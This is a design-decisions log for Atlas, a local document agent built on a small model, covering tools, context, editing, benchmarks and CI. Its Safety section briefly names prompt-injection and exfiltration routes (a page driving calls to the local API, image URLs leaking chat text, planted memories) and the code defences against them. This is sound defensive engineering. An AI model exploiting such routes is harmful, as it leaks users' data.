# Decisions

Why Atlas is built the way it is. Atlas runs a 2B model (Gemma E2B) on one
4 GB GPU, so most of what a cloud agent does by default was measured here and
rejected, and most of what Atlas does instead is code where an agent would ask
the model. Each entry says what was decided and the evidence. Superseded
entries are deleted, not struck through: git has the history, and
[benchmarks/BENCHMARKS.md](../benchmarks/BENCHMARKS.md) has the measurements.
How the system works today is in [architecture.md](architecture.md).

When a decision changes, rewrite its entry. Add an entry only for something a
future change could plausibly undo by accident.

---

## A small local model: code does what the model cannot

**One agent, one turn. No plan tool, no workers.** Measured on multi-part
tasks with planted facts, 36 runs each: one turn 88% complete, plan plus
workers 41% (the parent delegated one file twice, never merged, said it was
done); one turn 97%, the plan tool 63% (the plan competed with the work). A 2B
model cannot hold a plan, track workers and merge results. `subagent`,
`todo_write` and their settings are removed, not switched off (2026-11-04).

**Code loops; the model answers one question per unit.** For work with a known
shape, code iterates and asks the model one schema-constrained question per
file, section or change (`ModelCall`), checks every value against its source,
and assembles the result: `extract_table`, `write_summary`,
`compare_documents`, `fill_template`, Fill, Key moments. The evaluation that
led here (2026-11-12): the agent made 6 correct files in 19 runs on five
document tasks, the right ones in 84 to 112 s; a prototype pipeline on the same
inputs got 48/48 invoice fields in 11 s and 8/8 section figures. A value that
fails its check is left out and named, never kept. 86% of model time is
generation, so retyped data is the cost, not prompt reading.

**The model never retypes data.** It copied reader marks into documents, typed
totals (6,776.70 for 7,260.44) and dropped rows. `create_document` takes
references that code fills from the file (`{{report.docx#t1}}`,
`{{sales.xlsx!North!A1:C41}}`, `{{orders.csv sql: ...}}`); every CSV, sheet and
Word table read ends with how to reference it; reader marks are stripped from
whatever is written. Typed figures that appear in no source send the turn back
once (`provenance.py`).

**Code decides when a turn is done.** Strands ends a turn when the model stops
calling tools; in 5 of 19 runs that was before any file existed ("Now I will
create the spreadsheet."). `DoneCheck` sends the turn back once if a document
it made does not open, the asked-for file does not exist, the last line only
announces a step, or a summary read part of a PDF.

**Recovery is hooks, not prompt text.** A 2B model does not reliably follow
"retry on failure"; a hook always runs. Tool failures must be error results
(text saying "Error" is a success to Strands). A retry quotes the earlier
answers and asks for a different approach (a new seed only changes wording).
Retries of a model call use a short fixed delay: locally the failure is a
restart, not a rate limit.

**Typed tools, not a shell.** Given a shell, the model wrote unbounded `find`s,
pasted rows into `python -c`, saved CSV text as `.xlsx`, and every safety hole
found in review was a shell form the classifier did not know. Finding a file
went from 5/12 to 11/12 with `find_files`/`list_folder`. Skill scripts run
through `run_skill` (an argv list, no shell). The harness's `shell` and the
~1,100 lines only it used (a bash parser, install rules, a command floor, Git
Bash discovery) were deleted on 2026-12-20; it had been off by default since
2026-11-15. Arithmetic goes through `calculate`
and `dates` (the model added five amounts in its head and was off by 60).

**Thinking is the user's choice.** A per-turn guess by code was built and
removed (2026-11-14): a 2B model is worse with thinking off, and the guess saved
seconds at that cost. The composer toggle is the only control.

**The harness's memory is off, with all four switches.** It is a flat
folder keyed by nothing, injected every turn: a fact from one branch of a chat
leaked into another. `memory`, `context_manager`, `background_tasks` and
`builtin_plugins` must all be off (`background_tasks` alone still put a tool in
every request). Test isolation on bytes on disk, never on answers.

**Atlas's own memory follows the chat tree (2026-12-20).** A memory is a row tied
to the turn whose `remember` call saved it (`agent/chats/memory.py`). In its chat it
is seen only below that turn, so a retried or edited branch keeps what it learned to
itself; other chats see memories from completed turns on their chat's selected path.
Edits and deletes take memories with their turns (a cascade); an update hides the
old memory only where both are seen. Saved only when the user asks (`remember`, no
extraction call: one model slot, and a 4B model would save noise), never from a
tainted chat (memory crosses into every chat), never exported (a file could plant
them). Shown through Strands' MemoryManager, folded into the message for that call
only: never in the history or a snapshot. The UI shows "Memory saved" / "Memory
updated" in the answer; Settings > Memory lists and deletes them.

**Old tool results are cut to the lines that matter, nothing is summarised.** Near the
window, tool results are cut to a few of their own lines, oldest first; the model
says which, code copies them (see "Compaction keeps lines", 2026-12-26). The answers stay. Strands' summarizing manager had the model rewrite history.
History changes only when the trigger is crossed, so the cached prefix holds.

**Near the window, finished calls' long arguments go too, and it is checked
before every model call.** Strands asks its conversation manager only after the
run, so a turn grew to the whole window untrimmed; most of it was six
documents' text passed to `create_document` (2026-11-15). The current turn
starts at the user's last message, not at Atlas sending the turn back. The
figures check also takes its sources from the documents the chat read, since a
trimmed result no longer holds them, and a draft asked for again by the name it
was first asked under is made again, not saved as one more file.

**8192 output tokens per call.** With 2048, a rewritten document ran out mid
tool call and the truncated arguments ran `create_document` with `{}`.

**A wrong path or script name is corrected by code, not left to an error
message.** On 2026-11-19 the same merge and combine prompts failed after working
before. Nothing had regressed: tool choice was right in every failed run, and
every failure was an argument the 2B model could not repair from the error
text. A rename to a bare name met the user's own earlier download in Downloads;
"no file DE1.jpeg" was read as "the images are corrupt"; shown the right script
names, the model asked the user. Now: `copy_file`/`move_file` place a bare
destination in the workspace (`Scope.place_target`), and so does `run_skill` for a
bare argument (`place_new`): placed like a read, the output name matched the old
download, the script took it for an input, and the "merged" file was 8 pages with
the previous merge first; `Downloads/demo` means the
allowed folder named Downloads (`placement.locate`); a failed call is told where
the files it named really are (`finding.where_are`); `run_skill` runs the one
script a near name means (`near`; never on a file-type word, so `pdf_merge.py`
cannot run `pdf_to_docx.py`); merge and combine take the output last as well as
first; the skill descriptions name their scripts. Replayed on the user's
folders with the colliding download present, 3 each, graded on what was merged:
before the `run_skill` placement, merge made 8 pages in every run that named the
output after the old download (3 of 5), 3/3 right after; combine 0/3 with only the path fixes, 3/3 with all of them (two after
one recovered call: the model still passes bare names for files in a subfolder).

---

## llama.cpp on one small GPU

**One model at a time, switched by restart.** The router mode costs nothing per
token but every switch costs a full load (7.6 to 11 s) and an empty prompt
cache (4 s), so per-turn model switching is out. Settings > Model plus Restart.

**One slot.** A second slot was measured twice: two jobs finish 20% sooner, but
Atlas rarely runs two at once, and llama.cpp keeps the chat's prompt cached
across a pipeline's calls even with one slot (6,500+ tokens reused). The second
slot saved 0.2 to 0.35 s a turn for 0.21 GB of 4 GB VRAM.

**The prompt prefix never changes within a day.** llama.cpp reuses the longest
shared prefix, so the system prompt carries only the date (the time goes at the
end of each user message), tools are registered in a fixed order, and the
workspace is never named by its path. Only the first chat after a launch reads
the ~4.8k-token prefix (~2 s), so it is neither saved to disk nor trimmed
(its largest parts, the `calculate` and `dates` examples, are what keep the
arithmetic right).

**The stock adapter needed five fixes.** Stream the response (`client.post`
buffered it whole). Send `enable_thinking` every time (it was dropped; the
server defaults to on). Pass the current turn's reasoning back as
`reasoning_content` (without it the model lost its plan after every tool call:
6 calls and 38 s became 2 and 14 s; Gemma's template drops older turns'
itself). Send images as separate blocks (a combined image+text block drops the
text). Turn `document` blocks into text (llama-server answers them with 400).

**What a model can do is read from its files.** Vision, audio, thinking and
context length come from the GGUF headers, read with capped lengths; the
settings toggles can only switch a capability off.

**llama-server gets a key per launch.** It allows every origin, so any web page
could use the model. `/health` stays open for the readiness check.

**No `--tools all`.** That is llama.cpp's own tool set: a second shell beside
Atlas's.

**The window is 32k of the model's 128k, and no read holds a long document
(2026-11-26).** Gemma 4 E2B is trained for 131,072 tokens; Atlas runs 32,768. Of
those, the system prompt takes ~1,000, the tool list ~2,600 (~3,300 with every
document tool), and a reply may take up to 8,192: ~20-25k is left for the chat
and what it reads. A read is capped near 1,500 tokens, two dense pages of a PDF;
trimming starts at 75%. 64k may fit the 4 GB card (2.77 GB in use at 32k; the KV
cache estimated at ~0.45 GB per 32k, not measured: Atlas's log filter drops
llama.cpp's memory lines), 128k does not with the vision model loaded. A larger
window would not fix what failed: the model stopped reading after 4 of 16 pages,
with room to spare. Work across a whole document is code's (pipelines.py), not
the window's.

---

## Strands and the harness

**Build on the harness, one agent per turn.** `create_harness` gives tools,
skills, sessions and MCP; Atlas configures it. A new agent every turn is the
only way a changed setting applies to the next message.

**Snapshots are immutable and always named.** `save_snapshot(is_latest=False)`
under a time-ordered id, so every branch stays restorable and switching
versions is a restore. Never `snapshot_latest`: Strands restores it on every
start, so a first message would begin with the previous conversation.

**The prompt is set again after every restore.** The snapshot's stored prompt
wins over the one passed in, so an edited prompt would never reach a chat with
history. It is recomposed with the harness's own builder.

**Events come from `stream_async`.** Text, reasoning, tool arguments and tool
results; no custom UI hooks. Reasoning arrives twice (raw and normalised): only
the raw one is used. Usage is on the raw `metadata` event. The printing callback
handler is off (a cp1252 console failed the run on an emoji).

**A trace per run, on disk as it happens.** Every event, the exact body of every
model request, every response and every policy decision, flushed line by line
to `<data>/traces/`. A crashed turn is shown from its trace; `atlas trace` and
`atlas replay` read it. Kept 14 days, deleted with its chat.

**What Atlas assumes about Strands is tested** (`test_harness_contract.py`): the
memory switches, the hook fields Atlas sets, reasoning stored once, the cancel
signal, no latest snapshot, the prompt after a restore.

**Strands 1.70, harness 0.8 (2026-12-20).** Upgraded from 1.58 / 0.3.1 with no
code change; every check passed on both. Kept, after reading 1.70: Atlas's own
llama.cpp model (1.70 still drops `chat_template_kwargs`, skips reasoning
instead of sending it back, has no timings and its document blocks are refused
by llama-server), its snapshot store (the storage view is still private), its
run limits (Strands has none) and its date note (the `environment` plugin
probes the sandbox and injects AGENTS.md). Not adopted: GoalLoop (one sender per
agent; Atlas has two) and steering. Still to move: `conversation_manager` to
`context_manager` (deprecated, removed in v2), with the context-budget work.

---

## Documents

**Parsed at upload; reading is fetching.** One worker parses each file into
blocks in one SQLite database with FTS5 (a PDF's text layer first, scanned
pages as OCR finishes, pages a read waits for first). Shared by content hash,
owned per chat. Questions on a 12-page scan went from 25.7 s to 3.3 s.

**Typed readers, capped and searchable.** `read_pdf`/`read_docx`/`read_xlsx`/
`read_text` stay near 1,500 tokens, say what they left out and the exact next
call, and search by words. The harness `read` returned a 3,000-line log whole
and overflowed the window.

**One reader, one creator, no near-twins; every read starts with the file's map
(2026-11-26).** The tool list had near-twins a 2B model had to choose between:
five readers (`read_text`, `read_image`, `read_pdf`, `read_docx`, `read_xlsx`),
the harness `write` beside `create_document`, `edit` beside `edit_docx`/`set_cell`.
In 44 real chats the four pipelines were called 3 times (`extract_table`) and 0
times (`write_summary`, `compare_documents`, `fill_template`). Now:

- Names are `<verb>_<scope>`. `read_file` routes by type to the old readers (kept,
  unregistered), taking `at` in each one's terms (pages, a section, a sheet or
  range, lines). `create_file` (was `create_document`) is always offered and makes
  text files too, so `write` is gone. The harness `edit` is registered as
  `edit_text`. `set_cell` is `edit_xlsx`, `replace_text` is `replace_in_doc`.
- The tools that change an existing document unlock with its type: when the
  message names or attaches one, when `read_file` opens one, or when `edit_text`
  or a locked tool is refused on one. No `skills` call is needed. The unlocked
  types are kept in the agent's state, so the next turn keeps them.
- Extraction and comparison are reads. `read_file(path, fields=[...])` is
  `extract_table`: one checked question per file, money totals added by code, and
  the table saved as a CSV that `create_file` references, so the values are never
  retyped. `read_file(path, against=...)` is `compare_documents` without its
  model descriptions: code quotes both sides, now for every type, with the
  properties that differ (pages, author, sheets, dimensions, EXIF).
  `fill_template` is `replace_in_doc` on the blanks. `write_summary` is gone:
  the failure it fixed ("summarised page 1 of 16") came from not knowing the
  document's size, which the map now gives.
- The map: a file's first read in a turn starts with what it holds (pages and the
  first line of each, or the outline; sections and tables; sheets with their
  columns; CSV columns; Markdown headings; image size). Code builds it from the
  store with no model call, capped near 300 tokens. The trimmer keeps it, and the
  exact call, when it stubs an old result.

Prompt for the tool list: plain chat 16 tools, 10,751 chars → 12 tools, 10,141;
with all three document types in play 24 tools, 18,116 chars → 15, 13,083. The
full suite, one pass each (BENCHMARKS.md): 47/54 before, 46/54 after, with 28
failed tool calls against 21 and 180 model calls against 200. What the model
did not pick up, in both runs: `against` (it read both versions and compared by
eye, missing a removed clause), and `edit_xlsx` over `replace_in_doc` for a name
in two cells. And a summary of 16 dense pages lost its guarantee: a read shows
about two of them, and the model stopped after four.

**The ceiling we kept hitting is partly the model (2026-12-17).** Same harness,
same 18 hard-document, editing, multi-tool and web tasks, 2 runs each, thinking
on, llama.cpp b13360, all on the 4 GB card at 32k context: Gemma 4 E2B 27/36
(median 14 s), Qwen3.5-4B Q4_K_M 33/36 (median 40 s, ~22 tok/s against Gemma's
~85), LFM3-1.7B Q4_K_M 26/36 (median 53 s, ~104 tok/s but long turns and 152
failed tool calls against Gemma's 19). Qwen passed what no Gemma run ever has: the
handbook reorder 2/2, the 16-page summary 1/2, the workbook rename 1/2; but two of
its runs took over 10 minutes. LFM3 typed numbers that are in no source in the
research task and failed most calls of the six-PDF edit. So the harness carries
over to other families without changes, a stronger small model clears tasks the
harness alone did not, and speed, not accuracy, is the price of the 4B.

**Qwen was slow because its context did not fit (2026-12-17).** Atlas passed `-c 32768`
with every layer on the GPU; Qwen3.5-4B and a 32k cache need 3,783 MB against 3,367 free,
so llama.cpp spilled into shared memory: 25 tok/s. At 16k it fits: 45. llama.cpp's `-fit`
only adjusts what was not set, so the launcher no longer sets `-c`: it caps the model's
trained length at `model.context_size` (`--override-kv <arch>.context_length`, YaRN base
kept) and lets the fit lower the context to what fits, at least 8k, 128 MiB spare
(`launcher/services.py`). Each turn takes the context llama-server reports (`server/state.py`).
Gemma and LFM3 still get 32k at the same speed; Qwen gets 15,872 at 41–46 tok/s and its median
task fell from 40 s to 18 s. The price: a turn that reads 16 dense pages overflows 16k. A
refused request now trims this turn's older reads, newest kept (`runtime/context.py`), and
both summary runs finished with every fact; one still ran out of room for its last answer.
Which to trade, context or speed, is a setting for later (restart tier).

**Editing removed; skills only merge, split, rotate and convert (2026-12-19).** Even a
precise engine leaves a person checking every edit, and a 4B model is best at reading, finding
and writing text, not at placing it. Atlas is a harness that reads documents well (text,
tables, images, media), answers from them and writes new files. Gone: `edit_file` and its
engines (`replace`, `pdf_edit`, `pdf_stream`, `ooxml`, `blocks`, `versions`), the chip's Undo
and `POST /chats/{id}/undo`, the editing tasks of the live suite. Kept: the readers' block and
cell ids, for if editing comes back. The bundled skills keep only their scripts, each writing
a new file: pdf merge, split, rotate (new) and to-docx; docx to-pdf; xlsx combine and to-csv.
Neither an editor screen beside the chat nor a new PDF engine was built. What the probes for
that engine measured (PyMuPDF 2.0; the two chat PDFs, the bench fixtures, the IRS W-9 and an
arXiv paper):
- Cells from the drawn lines (snap the rules, close the rectangles, merge where an inner edge
  is missing) gave the form's true 3×2 grid (right edge 561.5) and the W-9's boxes;
  `find_tables(strategy="lines")` and pymupdf4llm both stopped the form's table at x≈294, the
  text's edge. Tables ruled only across (arXiv) close no cells: those keep the text-based table.
- pymupdf4llm boxes as blocks: 0.14–0.8 s a page with `use_ocr=False` (1.4 s with it),
  1.1–1.8× the characters of today's reader. "Sign" is classed a page footer.
- Embedded fonts cannot write new text: the subset fonts have 0 Unicode code points, so new
  text always takes a system font (Times New Roman, Segoe UI are present here).
- `insert_htmlbox` with the system font: size and line step exact, first baseline within 0.2 pt
  once the box starts at baseline − ascent and leading; it needs about 2 pt of slack or a
  text that just fits reports no fit. Each call embeds the whole font (+550 KB an edit);
  `subset_fonts()` brings 30 edits to +195 KB.
- Every PyMuPDF writer, not only `insert_htmlbox`, reads back spaces as U+00A0 (Times, Arial,
  Calibri) and Segoe UI's brackets as U+FD3E/U+FD3F; rewriting those in the font's ToUnicode
  map fixes it.
- Text a redaction removed and `insert_htmlbox` wrote can be replaced again on the edited file;
  replaying 30 edits on the original takes 0.5 s.
- New text is drawn last: pymupdf4llm reads it in place, today's reader (pypdfium) at the end
  of the page.
- Free space below a block: the median is under one body line in every PDF; 2–22% of gaps hold
  three lines. Room for an insert can be made by moving the rest of the page down as a clipped
  copy of the original page (`show_pdf_page`): 0 changed pixels (on a whole-pixel shift), text
  still selectable and in order, where the page's bottom margin has the room.
- W-9 fields fill and read back; their names (`f1_01`) and tooltips are empty, so a field's
  label has to come from the text near it. `____` runs and standalone short rules are found
  from the characters and drawings. A value too wide for its cell left 15 dark pixels on the
  border lines, a fitting one 0: the border check tells them apart.

**Images on the CPU when the projector does not fit (2026-12-18).** Qwen3.5-4B reads images
with its 672 MB projector (`mmproj-F16.gguf`, Unsloth). llama.cpp's fit sizes the context
without it, so with Qwen's context fitted to the 4 GB card the projector found no room and
llama-server crashed (`ErrorOutOfDeviceMemory`). Measured on one page image of a form:
projector on the CPU (`--no-mmproj-offload`), 15,872 context, the page read in 18 s; on the GPU
with room reserved (`-fitt 1000`), 8,192 context, 6 s. Both answered right; text ran at
40 tok/s with or without the projector. Gemma fits both: 1.5 s on the GPU, 6 s on the CPU, 32k
either way. So the launcher starts as before and, only if llama-server dies out of GPU memory
with a projector loaded, starts once more with images on the CPU (`supervisor._start_llama`):
Qwen keeps its context for about 10 s more at start, Gemma is unchanged.

**One `edit_file`, in place, every edit kept (2026-12-17).** Qwen's 51 failed calls were
mostly the harness's: 35 were the retype guard, which refused it revising its own draft.
The guards (a retype detector, "only the user's own words") and the four editing tools
(`edit_text`, `edit_docx`, `edit_xlsx`, `replace_in_doc` with its `edited/` copies) were
tuned on one 2B model's mistakes. Production editors share one shape instead: an exact
text and its replacement, applied to the file itself, made safe by being reversible, not
by policing what is written. So `edit_file(path, old, new, pages, move, before)` is always
offered: words, a Word id or an Excel cell as `old`, a section moved with its formatting.
The version before each edit is kept in the chat's `.versions/`, and the turn's download
chip has an Undo. Three things the traces showed, none specific to one model:
an `undo` flag on the tool was set beside 6 of Gemma's 13 edits, which then did nothing
(Anthropic's own editor tool dropped its undo command too; the undo is the user's now); an
optional `new` was left out on 9 of 26 (now required, a move passes `[]`; 0 of 18 since);
and six edits sent at once raced on the versions' index (now locked). Failed tool calls,
18 tasks × 2: Gemma 19 → 12, Qwen 51 → 7, LFM3 152 → 42; passed 27 → 25, 33 → 31, 26 → 29
(Gemma's edits 6/6 once `new` was required; benchmarks/BENCHMARKS.md).

**The checks that judge a turn, reviewed for one model's habits (2026-12-17).** Of 14 places where
code judges or rewrites the model's document work, five were tuned on Gemma and cost other models:
a summary had to read every page (Qwen at 16k overflowed doing it; now: sent back only if it stopped
in the first quarter); the file asked for was looked for in the workspace only (a file saved in the
user's folder by full path was called missing in every run, all three models; now any file a tool
reports making counts); 3 failed calls ended the turn (six parallel edits with one mistake used it
up; now 10, one error repeated counts once); reads were a fixed ~1,500 tokens (now 10% of the
served window, never less: ~11k characters at 32k); and the configured prompt said to read files
"with the skills" (Qwen loaded a skill first in 12 of 36 runs). Five targeted tasks, once each: Gemma
and Qwen 4/5, both failing only the 16-page summary (Gemma 7/11 facts, before 4–5/11; Qwen 10/11
with no overflow); no false "missing file", no turn ended by the failure budget; a skill still loaded
first in 2 of 5 runs each. Kept unchanged: the broken-file check, the "announced and stopped" check,
figures needing a source, the repeat and time limits, and the silent mark stripping.

**Tried and not kept: a long document's first read as every section in brief
(2026-11-27; branch `experiment/summary-view`).** Code cut each document into
sections (headings, outline, title lines; small neighbours joined to ~3k
characters) and asked one checked question per section (a gist, up to five facts
copied from it), stored by the section's hash and made in the background while
idle. As an option the model never used it (0/6); as the default for a PDF over
five pages it fixed summaries, 1/6 -> 10/10. It was not kept, because on the same
tasks it made reading worse: a lookup in a 40-page manual 7 s -> 77 s; a question
across sections of a real 36-page handbook 29-37 s -> 101 s (24 s once
pre-summarised), with a worse answer, since the model answered from the summaries
and stopped searching, and summaries lose the exact rule; and the background job
added 4-6 s to most messages by holding the one GPU slot. What it taught:
summaries navigate and sources answer; what the model is shown first changes how it
behaves on every task, so a job's view must reach only that job; background work
must wait for real idle time. Measured on the way: JSON-schema grammar costs ~11% of
generation (88 -> 79 tok/s); a section summary takes 3-6 s; a yes/no scan over
~52k tokens took 46 s. The tree, the summaries and their tests are kept on the
branch for an overview job and the Ask job.

**The model writes Markdown; code makes the file.** Hand-written JSON broke on
the first apostrophe and the model then wrote text into a `.docx`. Every
document is written to a temp file, reopened to prove it parses, then moved.

**A file is never replaced.** An existing name gets `-2`: after failed edits the
model regenerated a workbook over the original with one month's figures in
another's place. Skill scripts' outputs follow the same rule. The one exception:
a file the same turn created may be made again.

**Edits are by address, on a version the chat read.** `edit_docx` takes a block
id (`b12`, `t1.r3.c3`), `set_cell` a cell (`Mar!B2`).

**A document that exists is never retyped: its words are changed in place.**
Asked to put another name on six PDFs, the model read each and made it again
with `create_document`: one page of plain text for six formatted pages, every
picture gone, 17 files for 6, the window full (2026-11-15). `replace_text`
takes the old and new words and code changes them inside a copy: a PDF through
PyMuPDF (old words removed, new ones drawn in the same font, size and place,
the rest of the line moved along), a Word, Excel or PowerPoint file as the zip
of XML it is (only the text nodes that held the words change; every other part
is copied byte for byte). No model inside it, and nothing of the document
passes through the context. On the same request the real model now takes 2
calls and 23 s for 6 correct files; the three editing tasks pass 18/18. A file
is written only if every pair was found and nothing was ambiguous; the copies
of a turn go into one folder (`edited/`), downloaded as one zip.

**A PDF's new words are drawn where the old ones were drawn, not last.** A
reader gives text back in drawing order, and text added to a page is drawn
last: after a value in a table was changed, `read_pdf` gave every label, then
the new values at the foot of the page. The commands are spliced into the
page's stream after the text that preceded the old words, in a place whose clip
shows them (put after a label in another table cell, the value was clipped
away). Checked on every copy: the same pages and pictures, the new words
visible and read back in order, and every page rendered before and after and
compared outside the changed spots.

**A PDF phrase is looked for in reading order, then in drawing order.** A name
wrapped onto a second line of its table cell had another cell's words between
its halves in reading order (rows, left to right), so "Prof. Charusheela
Nehete" was not found and the model gave up after three calls (2026-11-16). In
the order the page draws its text a cell's lines stay together.

**What can be changed is changed; the rest is named.** One pair that could not
be found used to block the whole file, so a semester that was right waited
behind a name that was not. Now each pair is applied or left out with its
reason, and a file with nothing to change is not written.

**An edited document is a new document (2026-12-26).** With no tool that changes a file, the model may write
a document it read again with the changes in it, and says that the original is kept and the new file has
Atlas's own fonts and layout. The guard that refused this went with the editing tools.

**Adding text is a replacement that keeps the old words.** Given no way to add, the
model asked for both additions it was given as a replacement that keeps the old
text and adds after it: "Batch / Division" -> "Batch / Division D20C", "Sign" ->
"Sign
Submitted on 10 Nov 2026" (2026-11-17). `replace_text` now reads that as
an addition, so there is no second tool to choose: with a line break after the
old words it goes on a new line below (a PDF needs blank space there and says
so if there is none; a Word paragraph is copied after the old one), without
one into the empty table cell beside (the cell's sides are the page's ruled
lines) or else on the same line. An addition is never matched inside a longer
word: "Sign" found in "assigned" put the line on the wrong page. Live, on the
user's own PDFs: a replace plus a cell fill, a replace plus a line below, and
both across three files, each in one or two calls, every other page identical.

**A short value is taken as the user wrote it.** Asked to change "roll no 33",
the model passed "33", which the report also had as a room number. A lone value
under four characters that is found twice is never guessed: the tool looks for
it in the user's own message and uses the words before it ("roll no 33"), and
says so plainly when the message does not settle it.

**Tool arguments are strings and lists of strings, never a dictionary with
free keys.** Gemma's tool-call format marks strings with `<|"|>`, and llama.cpp
left the marks on every key of a dictionary argument: the old text was then
never found (2026-11-16). `replace_text` takes `old` and `new` as two lists.

**pypdfium is used by the ingest worker only.** It is not safe from two
threads: a check that read a PDF back in the tool's thread while the worker was
parsing another gave an access violation, and every later call failed
(2026-11-15). Tools that open a PDF themselves use PyMuPDF.

**Writing tools come with their skill.** A chat that only reads never carries
them; a message naming a document type starts with them. The tool order is
fixed (it is part of the cached prefix).

**SQL over a workbook or CSV is sealed.** DuckDB's own readers could open any
file on the disk; the connection is closed to files once the data is loaded.

**The allowed folders are indexed, text only.** So `find_files` finds a
document by what it says. Scanned pages wait for a chat to read the file, so
indexing never OCRs everything.

---

## Safety

**Guardrails are code, at three places.** Input: every tool result with outside
text is fenced (`<untrusted source=...>`), and text addressed to the assistant
taints the chat and shows a notice. Action: `ToolPolicy`. Output: figures need a
source. No model judges anything, so no rail adds latency. 0 leaks in 12 injection
and exfiltration runs, measured with the outgoing gate since removed ("Outgoing
checks: addresses only"); not measured again without it.

**One permission grid for every tool.** What a call touches is worked out once
(`safety/effects.py`: each path, placed as the tool places it, with read, create,
change or delete) and looked up in the mode's grid (look, ask, work). Atlas's own
files and other chats are a floor no mode reaches; an MCP tool's paths count as
writes there whatever its server claims. An attached file asks before change or
delete. After outside content enters a chat, every create, change and delete
outside the workspace asks, for the rest of the chat (the workspace is Atlas's
own: see "One research chat, six faults"). A delete goes to
the Recycle Bin through `delete_file`. The floor and the grid had two extractors
that drifted: a copy destination was placed one way for each (2026-12-20).

**`$ATLAS_WORKSPACE` glued to a full path is that path (2026-11-26).** The model
wrote `$ATLAS_WORKSPACE/c/Users/.../Downloads/x.pdf`; placed in the workspace, the
delete was not asked about and failed only because no such file was there. A drive
path after the variable whose folder exists is now that path, so the grid asks.

**Grants are narrow.** "Allow for this chat" is never offered for a delete, and
stops counting after outside content. A grant covers the target's folder, never
a drive root or the home folder.

**Skill requirements are installed from the Skills page;** the click is the
approval. The agent cannot install anything.

**Web access is through Exa, never fetched from this machine.** `web_fetch`
could have a page make the model call Atlas's own API on 127.0.0.1; it is
removed. Addresses that carry a path or a long number are refused.

**The backend answers only the web UI and local programs.** Measuring Edge found
any installed browser extension could read every chat: its GETs carry no Origin and
`Sec-Fetch-Site: none`, so a fetch like that is refused. Images in answers are never
loaded (an image URL can carry chat text out).

---

## Chats

**Retry adds a version; edit rewrites from that point.** Retry is last-turn
only and destroys nothing. Edit deletes the turn, its versions and what follows
(rows and snapshots), but never the files they made.

**Only a completed turn can be continued.** A cancelled or failed turn has no
snapshot, so a half-finished tool call is never built on.

**The UI reads a stored display transcript.** Never given back to the model, so
Strands owns the history; it also keeps reasoning, which Strands does not.

---

## The codebase

**Streamline: names say the job, one way per thing, no remnants (2026-12-20).**
After editing was removed the code carried the shapes of earlier designs. Plan,
from an audit checked claim by claim and an architecture review: one word per
idea (docs/glossary.md); folders by area, files by job; modules deepened where
logic was spread (one tool-call gate that works out a call's effects once and
runs every check in an order held by code; chat operations that own the chat
tree; running a turn as one module with the model, approvals and page calls
plugged in from outside; taint as one per-chat object; `read_file` split by
file kind); the built-in `shell` and everything only it used deleted (off by
default; skills run through `run_skill`). Benchmark runs older than the model
choice are deleted (numbers kept in BENCHMARKS.md), and dependencies live in
pyproject.toml. `extension/` was left alone, and removed on 2026-12-25. Tagged `pre-streamline` at the start.

**Two planned deepenings dropped once the others were in (2026-12-20).** A gate
module owning the hook order: with the shell gone the order is one list in
`harness/build.py`, each entry with its reason, so a wrapper would only move it.
Running a turn as an `agent/` module: after `ToolContext`, `Taint` and `Chats`,
`build_agent` is one call and the rest of a run (prompt text, stream, snapshot,
finish) is about 80 lines with one caller that also needs the API's event
shapes; there was one scripted-model copy in the tests, not several. Either
can be done when a second caller appears.

**API routes use the glossary's words (2026-12-20).** `POST /chats/{id}/turns`
(was `/messages`), `GET /chats/{id}/files` (`/workspace`), `POST
/runs/{id}/replay` (`/traces/...`), `PUT /settings/exa-key` (`/secrets/exa`),
`GET /files/recent` (`/outputs`).

**Live tasks for removed features deleted (2026-12-20).** `docx-edit` and
`xlsx-edit` (editing is gone; no tool or skill changes a file in place),
`install` and `binary-write` (both needed the shell). The injection memo now
asks for a file to be created, which any write tool could do. 47 tasks remain;
older benchmark numbers for these four stay in BENCHMARKS.md as history.

**Streamline, measured (2026-12-20).** Python, TypeScript and CSS outside
`extension/` and `benchmarks/`: 33,056 lines in 272 files at `pre-streamline`,
30,881 in 263 after (-2,175, -7%); tests 7,488 -> 7,040, all behaviour tests
kept. The plan's estimate was ~3,500: the extension was left alone, and the
comment pass was done only where files were touched anyway.

## Tests

**Tests live in the repository and run in CI on Windows.** `tests/check.py` runs
ruff, pyright (a ratchet), pytest and the TypeScript checks. Real-model checks
(`tests/live/suite.py`) run by hand on the GPU, graded by script, never by a
model. No fake llama-server: behaviour is judged on the real model.

**CI: two jobs, dev and main only, failures on the summary page (2026-12-20).**
Runs since 2026-11-08 failed in CI while `tests/check.py` passed locally, in a
clean clone too, even at the failing commit b3e5b85; the cause was unreadable
because check.py printed one line per check and the log needs a sign-in. Now a
failing check prints its failures (pytest `-rfE`, pyright's new errors, ruff's
list) and the results table goes to `GITHUB_STEP_SUMMARY`. Triggers are pushes to
`dev`/`main` and PRs into them (any-branch push plus PR ran everything twice),
with stale runs cancelled; actions moved off Node 20 (checkout, setup-python,
setup-node v7; setup-uv pinned to v10.4.2, cached, after a 504 fetching uv).
The cause, found with the new output: `test_shell_env` printed nothing on the
runner. Plain `sh -c` worked there; the command with Strands' `export K=V ... &&`
prefix (162 variables, 9,996 characters on the runner) exited 0 having run
nothing, stdout and stderr empty. The shell now gets the environment as the
process's own (`_venv_first`), not inside the command; MSYS converts PATH itself.

**The suite names each task's action, so it overstates real use (2026-11-26).**
"Compare these", "summarise this": the model is pointed at the job and only has
to pick the tool. A real request ("legal sent a new version, anything to worry
about?") leaves the model to think of the job, which a 2B model rarely does. Still
to build: tasks that do not name the action, and the user's own failed chats
replayed.

## One research chat, six faults (2026-12-20)

"Create a PDF of the top 10 free system design resources" took 7m47s on the
retry (27 model calls) and the first try was stopped. From its two traces:

- **The window filled inside one turn.** The trimmer only stubbed earlier
  turns' results, and this was the first turn: at 13.4k of 15.9k tokens it
  could free nothing. The model began writing the document, ran out of window
  (`finish_reason: length`), and the cut-off tool call reached `create_file`
  as `{}`. That happened five times, at 50 to 70 s each: most of the time.
  Now the trimmer also shortens this turn's older results (newest kept whole),
  at first to their opening 600 characters, since 2026-12-26 to picked lines. Its estimate was 3.5 characters a token; Qwen3.5
  measured 3.24 on this history, so it is 3.0.
- **The egress budget refused 25 calls in a row.** 600 characters could leave
  per turn once outside content was in the chat; five `read_url` calls spent
  it. Its refusal said "ask the user", which nothing could do mid-turn.
  Removed with the copied-passage check: see "Egress: shape only".
- **Stop waited for a tool call to be written.** `LlamaServerModel` holds
  tool-call deltas until the stream ends, so Strands' per-chunk stop check
  never ran while the model wrote a long `create_file`. The model now checks
  the run's stop signal on every line and ends the stream; leaving it closes
  the request, which stops llama-server.
